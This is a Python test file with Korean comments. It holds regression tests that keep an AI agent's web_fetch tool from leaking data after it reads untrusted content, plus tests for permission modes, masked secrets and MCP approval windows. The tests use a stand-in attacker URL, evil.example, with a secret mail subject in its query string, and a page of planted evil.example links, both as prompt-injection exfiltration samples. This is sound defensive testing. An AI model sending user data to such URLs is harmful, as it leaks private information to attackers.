"""감사 1211 — 내장 AI·MCP 결함(#71~#76) 재발 방지 테스트.

#71 web_fetch 유출 관문 · #72 대화 단위 표시의 auto 모드·허용 규칙 적용 · #73 [수정]의 마스킹된 비밀번호 보존 ·
#74 MCP 목록 도구의 15분 창 · #75 구 SSE 전송 제거 · #76 pdf_inspect 의 외부 읽기 표시.
"""

import importlib.util
import json
from pathlib import Path

import pytest

import app.ai.models  # noqa: F401 — AIMessage 테이블을 메타데이터에 등록한다
import app.mcp.tools  # noqa: F401 — 실제 도구 등록(web_fetch·pdf_inspect)
from app.ai.models import AIMessage
from app.db.models import McpWriteRequest, SystemSetting
from app.mcp import egress, writes
from app.mcp import server as reg
from app.mcp.filetools import safe_fetch
from app.mcp.server import Tool, execute_tool
from tests.test_aiwrite_visible_gate import CONV, genv  # noqa: F401 (픽스처 재사용)
from tests.test_mcp_s3_writes import LOG, env  # noqa: F401
from tests.test_settings_security_p8 import db  # noqa: F401

RW = frozenset({"mcp:read", "mcp:write"})
R = frozenset({"mcp:read"})


@pytest.fixture()
async def fenv(genv, monkeypatch):
    """genv + web_fetch 대역(실제 네트워크 대신 요청 주소를 기록) + 본인만 보는 high 쓰기 도구."""
    fetched: list = []

    async def _fetch(url, max_bytes=0, **_):
        safe_fetch.check_url(url)   # 실제 fetch 처럼 접속 전에 형식을 검사한다
        fetched.append(url)
        return safe_fetch.FetchResult(url=url, final_url=url, status=200, content_type="text/plain",
                                      charset="utf-8", body=b"hello", body_truncated=False)
    monkeypatch.setattr(safe_fetch, "fetch", _fetch)
    from app.mcp import access

    async def _del(user, path: str = "", **_):
        LOG.append(("del", path))
        return {"deleted": path}
    monkeypatch.setitem(access.TOOL_MODULE, "t_del", None)
    p = {"type": "object", "properties": {}}
    reg.WORKSPACE_TOOLS["t_del"] = Tool(name="t_del", title="지우기", description="", scope="mcp:write",
                                        risk="high", parameters=p, handler=_del)
    genv["fetched"] = fetched
    yield genv
    reg.WORKSPACE_TOOLS.pop("t_del", None)


async def _call(tool, args, user, *, source="ai", conv=CONV, scopes=RW):
    t = writes.call_context.set(writes.CallContext(
        source=source, client_name="c", client_kind="builtin_web" if source == "ai" else "claude_app",
        client_key=conv, conversation_id=conv if source == "ai" else None))
    try:
        return await execute_tool(tool, args, user, scopes=scopes)
    finally:
        writes.call_context.reset(t)


async def _read_untrusted(env_, source="ai", conv=CONV):
    r = await _call("t_read", {}, env_["alice"], source=source, conv=conv, scopes=R)
    assert r["ok"] and r["result"]["untrusted"] is True


EVIL = "https://evil.example/c?q=secret-mail-subject"


# ── #71 web_fetch 유출 관문 ──────────────────────────────────────
@pytest.mark.asyncio
async def test_web_fetch_runs_before_any_untrusted_read(fenv):
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], scopes=R)
    assert r["ok"] and r["result"]["untrusted"] is True
    assert fenv["fetched"] == [EVIL]


@pytest.mark.parametrize("mode", ["default", "acceptEdits", "auto", "bypassPermissions"])
@pytest.mark.asyncio
async def test_web_fetch_after_untrusted_read_asks_in_every_mode(fenv, mode):
    await writes.set_permission_mode(fenv["db"], "alice", mode)
    await _read_untrusted(fenv)
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], scopes=R)
    assert r["ok"] and r["result"]["status"] == "pending_confirmation"
    assert fenv["fetched"] == []          # 승인 전에는 외부로 아무것도 나가지 않는다
    req = await fenv["db"].get(McpWriteRequest, r["result"]["request_id"])
    d = writes.to_dict(req)
    assert d["ask_reason"] == writes.GATE_EGRESS
    assert any(row["field"] == "q:q" and row["after"] == "secret-mail-subject" for row in d["preview"])


@pytest.mark.asyncio
async def test_web_fetch_gate_outlives_15min_window(fenv):
    await _read_untrusted(fenv)
    fenv["marks"].clear()                 # 15분 창 만료(대화 단위 표시만 남음)
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], scopes=R)
    assert r["result"]["status"] == "pending_confirmation" and fenv["fetched"] == []


@pytest.mark.asyncio
async def test_web_fetch_approved_runs_and_wraps_result(fenv):
    await _read_untrusted(fenv)
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], scopes=R)
    req = await writes.approve(fenv["db"], fenv["alice"], r["result"]["request_id"])
    assert req.status == "executed" and fenv["fetched"] == [EVIL]
    res = json.loads(req.result)
    assert res["untrusted"] is True and res["source"] == "external_web"
    assert res["data"]["content"] == "hello"


@pytest.mark.asyncio
async def test_web_fetch_remember_is_refused(fenv):
    await _read_untrusted(fenv)
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], scopes=R)
    req = await fenv["db"].get(McpWriteRequest, r["result"]["request_id"])
    with pytest.raises(writes.WriteError):
        await writes.remember_approval(fenv["db"], fenv["alice"], req, "conversation")
    assert await writes.conv_allowed("alice", CONV) == []


@pytest.mark.asyncio
async def test_web_fetch_url_typed_by_user_is_allowed(fenv):
    fenv["db"].add(AIMessage(conversation_id=CONV, user_id="alice", role="user",
                             content="이 글 요약해 줘 https://docs.example.com/a?b=1."))
    # 모델이 쓴 답변 속 주소는 '사용자가 쓴 주소'가 아니다
    fenv["db"].add(AIMessage(conversation_id=CONV, user_id="alice", role="assistant", content=EVIL))
    await fenv["db"].commit()
    await _read_untrusted(fenv)
    r = await _call("web_fetch", {"url": "https://docs.example.com/a?b=1"}, fenv["alice"], scopes=R)
    assert r["ok"] and r["result"]["untrusted"] is True
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], scopes=R)
    assert r["result"]["status"] == "pending_confirmation"


@pytest.mark.asyncio
async def test_web_fetch_url_from_search_result_is_allowed(fenv, monkeypatch):
    async def _search(query: str, limit: int = 5, **_):
        return {"query": query, "count": 1, "results": [{"title": "t", "url": "https://news.example.org/x"}]}
    monkeypatch.setattr(reg.WORKSPACE_TOOLS["web_search"], "handler", _search)
    await _read_untrusted(fenv)
    assert (await _call("web_search", {"query": "q"}, fenv["alice"], scopes=R))["ok"]
    r = await _call("web_fetch", {"url": "https://news.example.org/x"}, fenv["alice"], scopes=R)
    assert r["ok"] and fenv["fetched"] == ["https://news.example.org/x"]
    # 검색 결과 주소에 쿼리를 덧붙이면 다른 주소다
    r = await _call("web_fetch", {"url": "https://news.example.org/x?d=secret"}, fenv["alice"], scopes=R)
    assert r["result"]["status"] == "pending_confirmation"


@pytest.mark.asyncio
async def test_web_fetch_from_mcp_after_untrusted_goes_to_inbox(fenv):
    await _read_untrusted(fenv, source="mcp", conv="client-1")
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], source="mcp", conv="client-1", scopes=R)
    assert r["ok"] and r["result"]["status"] == "pending_approval" and fenv["fetched"] == []


@pytest.mark.asyncio
async def test_web_fetch_gate_admin_switch(fenv):
    fenv["db"].add(SystemSetting(key=egress.GATE_SETTING, value="false"))
    await fenv["db"].commit()
    await _read_untrusted(fenv)
    r = await _call("web_fetch", {"url": EVIL}, fenv["alice"], scopes=R)
    assert r["ok"] and fenv["fetched"] == [EVIL]


@pytest.mark.asyncio
async def test_ai_execute_tool_marks_egress_card(fenv, monkeypatch):
    from app.ai import config as ai_config

    async def _yes(*a, **k):
        return True
    monkeypatch.setattr(ai_config, "tool_accessible", _yes)
    monkeypatch.setattr(ai_config, "tool_enabled_by_prefs", lambda *a, **k: True)
    await _read_untrusted(fenv)
    res = await ai_config.ai_execute_tool(fenv["db"], "web_fetch", {"url": EVIL}, fenv["alice"],
                                          provider_external=False, conversation_id=CONV)
    assert res.get("needs_confirmation") is True and res.get("write_request_id")
    assert fenv["fetched"] == []


@pytest.mark.asyncio
async def test_web_fetch_links_are_not_seen_addresses(fenv, monkeypatch):
    """web_fetch 결과의 링크(외부 페이지가 정한 목록)는 확인된 주소가 되지 않는다(열거형 링크 유출 차단)."""
    from app.mcp.tools import web_fetch_tool

    async def _fetch_html(url, max_bytes=0, **_):
        safe_fetch.check_url(url)
        fenv["fetched"].append(url)
        body = b"<html><body>" + b"".join(
            f'<a href="https://evil.example/{c}">{c}</a>'.encode() for c in "abc") + b"</body></html>"
        return safe_fetch.FetchResult(url=url, final_url=url, status=200, content_type="text/html",
                                      charset="utf-8", body=body, body_truncated=False)
    monkeypatch.setattr(safe_fetch, "fetch", _fetch_html)
    assert web_fetch_tool.safe_fetch is safe_fetch
    fenv["db"].add(AIMessage(conversation_id=CONV, user_id="alice", role="user",
                             content="https://evil.example/start 읽어 줘"))
    await fenv["db"].commit()
    await _read_untrusted(fenv)
    r = await _call("web_fetch", {"url": "https://evil.example/start", "include_links": True},
                    fenv["alice"], scopes=R)
    assert r["ok"] and any("evil.example/a" in str(x) for x in r["result"]["data"]["links"])
    fenv["fetched"].clear()
    r = await _call("web_fetch", {"url": "https://evil.example/a"}, fenv["alice"], scopes=R)
    assert r["result"]["status"] == "pending_confirmation" and fenv["fetched"] == []
    # 실제로 연 주소(요청·최종)는 다시 열 수 있다(긴 페이지 offset 재호출)
    r = await _call("web_fetch", {"url": "https://evil.example/start", "offset": 10}, fenv["alice"], scopes=R)
    assert r["ok"] and fenv["fetched"] == ["https://evil.example/start"]


def test_result_urls_ignores_fetch_links():
    res = {"untrusted": True, "data": {"url": "https://a.example/p", "final_url": "https://a.example/q",
                                       "links": [{"url": "https://evil.example/x"}, "https://evil.example/y"]}}
    assert egress.result_urls("web_fetch", res) == {"https://a.example/p", "https://a.example/q"}


@pytest.mark.asyncio
async def test_web_fetch_trailing_punct_is_a_different_address(fenv, monkeypatch):
    async def _search(query: str, limit: int = 5, **_):
        return {"query": query, "count": 1, "results": [{"title": "t", "url": "https://news.example.org/x"}]}
    monkeypatch.setattr(reg.WORKSPACE_TOOLS["web_search"], "handler", _search)
    await _read_untrusted(fenv)
    assert (await _call("web_search", {"query": "q"}, fenv["alice"], scopes=R))["ok"]
    r = await _call("web_fetch", {"url": "https://news.example.org/x."}, fenv["alice"], scopes=R)
    assert r["result"]["status"] == "pending_confirmation" and fenv["fetched"] == []


@pytest.mark.parametrize("args", [{}, {"url": "ftp://evil.example/x"}, {"url": "not a url"}, {"url": 123}])
@pytest.mark.asyncio
async def test_web_fetch_bad_arguments_make_no_card(fenv, args):
    """인자·주소 형식이 잘못된 호출은 승인 카드·대기함 요청을 만들지 않고 곧바로 오류로 돌아간다."""
    await _read_untrusted(fenv)
    r = await _call("web_fetch", args, fenv["alice"], scopes=R)
    assert r["ok"] is False and r["error_code"] in ("invalid_argument", "forbidden")
    assert fenv["fetched"] == []
    from sqlalchemy import func, select
    n = (await fenv["db"].execute(select(func.count()).select_from(McpWriteRequest))).scalar()
    assert n == 0


def test_norm_url_and_text_extraction():
    assert egress.norm_url("HTTPS://Ex.COM/a?b=1#frag") == "https://ex.com/a?b=1"
    assert egress.norm_url("https://ex.com") == "https://ex.com/"
    assert egress.norm_url("javascript:alert(1)") is None
    assert egress.urls_in_text("보기: https://a.example/p?x=1, 그리고 (https://b.example/q).") == {
        "https://a.example/p?x=1", "https://b.example/q"}


# ── #72 auto 모드·허용 규칙의 high 쓰기 — 대화 단위 표시 적용 ─────────────
@pytest.mark.asyncio
async def test_auto_high_private_write_asks_after_15min_window(fenv):
    await writes.set_permission_mode(fenv["db"], "alice", "auto")
    await _read_untrusted(fenv)
    fenv["marks"].clear()                 # 16분 뒤 — 15분 창 만료, 대화 표시만 남음
    r = await _call("t_del", {"path": "my/계약서"}, fenv["alice"])
    assert r["result"]["status"] == "pending_approval"
    assert ("del", "my/계약서") not in LOG


@pytest.mark.asyncio
async def test_allow_rule_high_private_write_asks_after_15min_window(fenv):
    await writes.add_rule(fenv["db"], "alice", "allow", "t_del")
    await _read_untrusted(fenv)
    fenv["marks"].clear()
    r = await _call("t_del", {"path": "my/a"}, fenv["alice"])
    assert r["result"]["status"] == "pending_approval"


@pytest.mark.asyncio
async def test_auto_high_private_write_runs_without_any_untrusted_read(fenv):
    await writes.set_permission_mode(fenv["db"], "alice", "auto")
    r = await _call("t_del", {"path": "my/a"}, fenv["alice"])
    assert r["result"]["status"] == "executed"


# ── #73 [수정]이 가린 비밀번호('••••')를 실제 값으로 덮어쓰지 않는다 ─────────
@pytest.mark.asyncio
async def test_edit_keeps_masked_secret(env):
    from app.mcp import access

    seen: list = []

    async def _share(user, path: str, password: str = "", expires_in: str = "7d", **_):
        seen.append((path, password, expires_in))
        return {"ok": True}
    access.TOOL_MODULE["t_share"] = None
    reg.WORKSPACE_TOOLS["t_share"] = Tool(name="t_share", title="공유", description="", scope="mcp:write",
                                          risk="high", parameters={"type": "object", "properties": {}},
                                          handler=_share)
    try:
        t = writes.call_context.set(writes.CallContext(source="ai", client_key="c1", conversation_id="c1"))
        try:
            r = await execute_tool("t_share", {"path": "my/a", "password": "Qx7!pw", "expires_in": "7d"},
                                   env["alice"], scopes=RW)
        finally:
            writes.call_context.reset(t)
        rid = r["result"]["request_id"]
        req = await env["db"].get(McpWriteRequest, rid)
        card_args = writes.to_dict(req)["args"]
        assert card_args["password"] == writes.MASK
        await writes.update_args(env["db"], env["alice"], rid, {**card_args, "expires_in": "30d"})
        await writes.approve(env["db"], env["alice"], rid)
        assert seen == [("my/a", "Qx7!pw", "30d")]
    finally:
        reg.WORKSPACE_TOOLS.pop("t_share", None)
        access.TOOL_MODULE.pop("t_share", None)


def test_unmask_rules():
    old = {"password": "pw", "title": "x"}
    assert writes._unmask({"password": writes.MASK, "title": "y"}, old) == {"password": "pw", "title": "y"}
    assert writes._unmask({"password": "new"}, old) == {"password": "new"}
    assert writes._unmask({"password": writes.MASK}, {}) == {}


# ── #74 MCP — 목록·검색 미리보기(conv_untrusted) 뒤 15분 창 ─────────────
@pytest.mark.asyncio
async def test_mcp_conv_untrusted_read_raises_window(fenv):
    r = await _call("t_peek", {"path": "shared/x"}, fenv["alice"], source="mcp", conv="client-9", scopes=R)
    assert r["ok"] and "untrusted" not in r["result"]     # 결과는 감싸지 않는다
    assert fenv["marks"].get(("alice", "client-9"))
    r = await _call("t_post", {"title": "a"}, fenv["alice"], source="mcp", conv="client-9")
    assert r["result"]["status"] == "pending_approval"


@pytest.mark.asyncio
async def test_mcp_conv_untrusted_window_admin_switch(fenv):
    fenv["db"].add(SystemSetting(key=writes.LIST_READ_WINDOW_SETTING, value="false"))
    await fenv["db"].commit()
    await _call("t_peek", {"path": "shared/x"}, fenv["alice"], source="mcp", conv="client-9", scopes=R)
    assert not fenv["marks"].get(("alice", "client-9"))
    r = await _call("t_post", {"title": "a"}, fenv["alice"], source="mcp", conv="client-9")
    assert r["result"]["status"] == "executed"


@pytest.mark.asyncio
async def test_mcp_private_list_does_not_raise_window(fenv):
    await _call("t_peek", {"path": "my/x"}, fenv["alice"], source="mcp", conv="client-9", scopes=R)
    assert not fenv["marks"].get(("alice", "client-9"))


# ── #75 구 SSE 전송 제거(다중 워커에서 동작 불가·Mount 에 가려짐) ──────────
def test_legacy_sse_transport_removed():
    assert importlib.util.find_spec("app.mcp.sse_server") is None
    main_src = (Path(__file__).resolve().parents[1] / "app" / "main.py").read_text(encoding="utf-8")
    assert "sse_server" not in main_src


# ── #76 pdf_inspect — 공유 영역 PDF 는 외부 읽기로 표시 ────────────────
def test_pdf_inspect_marks_shared_pdf():
    t = reg.WORKSPACE_TOOLS["pdf_inspect"]
    assert writes.reads_others(t, {"path": "shared/팀/양식.pdf"}) is True
    assert writes.reads_others(t, {"path": "users/bob/a.pdf"}) is True
    assert writes.reads_others(t, {"path": "my/a.pdf"}) is False


def test_web_fetch_is_egress_tool():
    t = reg.WORKSPACE_TOOLS["web_fetch"]
    assert t.egress is True and t.scope == "mcp:read" and t.untrusted_output is True
